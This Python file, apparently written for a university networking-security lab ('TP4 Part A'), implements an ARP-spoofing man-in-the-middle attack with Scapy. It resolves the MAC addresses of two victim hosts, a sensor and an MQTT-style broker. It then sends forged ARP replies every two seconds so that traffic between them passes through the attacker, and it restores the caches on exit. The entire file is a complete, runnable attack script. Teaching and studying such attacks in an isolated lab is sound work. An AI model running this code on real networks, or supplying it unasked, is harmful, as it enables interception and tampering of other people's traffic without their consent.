"""TP4 Part A - step 2: ARP spoofing with Scapy.

The LAN is switched (Docker bridge / real Wi-Fi AP), so the attacker normally
only sees its own traffic. ARP has no authentication: any host can claim any IP.
We abuse that to poison two caches:

  - Tell the SENSOR that the BROKER's IP is at the attacker's MAC.
  - Tell the BROKER that the SENSOR's IP is at the attacker's MAC.

After this, traffic between sensor and broker is delivered to the attacker,
who now sits in the middle. We refresh the lie every 2 s because the real
owners keep re-announcing themselves.

On exit we send correct ARP replies to heal the caches (clean teardown).

Usage (inside the attacker container):
    python arp_spoof.py <victim1_ip> <victim2_ip>
e.g.
    python arp_spoof.py 172.30.0.11 172.30.0.10      # sensor <-> broker
"""
import os
import sys
import time
from scapy.all import ARP, Ether, send, srp, get_if_hwaddr, get_if_list, conf

# In the container scapy may default to loopback; force the real LAN interface.
_pref = os.environ.get("IFACE")
if _pref:
    conf.iface = _pref
else:
    for _i in get_if_list():
        if _i != "lo":
            conf.iface = _i
            break


def mac_of(ip):
    """Resolve a host's real MAC with a broadcast ARP who-has."""
    ans, _ = srp(
        Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
        timeout=3, retry=3, verbose=0,
    )
    for _, r in ans:
        return r.hwsrc
    raise RuntimeError(f"could not resolve MAC of {ip} (is it up?)")


def poison(target_ip, target_mac, spoof_ip):
    """Make target believe spoof_ip is at our MAC (op=2 = is-at reply)."""
    send(ARP(op=2, pdst=target_ip, hwdst=target_mac,
             psrc=spoof_ip, hwsrc=attacker_mac), verbose=0)


def restore(target_ip, target_mac, real_ip, real_mac):
    """Send the correct mapping several times to heal the ARP cache."""
    send(ARP(op=2, pdst=target_ip, hwdst=target_mac,
             psrc=real_ip, hwsrc=real_mac), count=5, verbose=0)


if __name__ == "__main__":
    v1, v2 = sys.argv[1], sys.argv[2]
    iface = conf.iface
    attacker_mac = get_if_hwaddr(iface)
    print(f"[arp] attacker iface={iface} mac={attacker_mac}", flush=True)

    v1_mac = mac_of(v1)
    v2_mac = mac_of(v2)
    print(f"[arp] {v1} is really at {v1_mac}", flush=True)
    print(f"[arp] {v2} is really at {v2_mac}", flush=True)
    print(f"[arp] poisoning: {v1} and {v2} will now point to {attacker_mac}",
          flush=True)

    try:
        while True:
            poison(v1, v1_mac, v2)   # tell v1 that v2 is at our MAC
            poison(v2, v2_mac, v1)   # tell v2 that v1 is at our MAC
            time.sleep(2)
    except KeyboardInterrupt:
        print("[arp] restoring ARP caches...", flush=True)
        restore(v1, v1_mac, v2, v2_mac)
        restore(v2, v2_mac, v1, v1_mac)
        print("[arp] done.", flush=True)
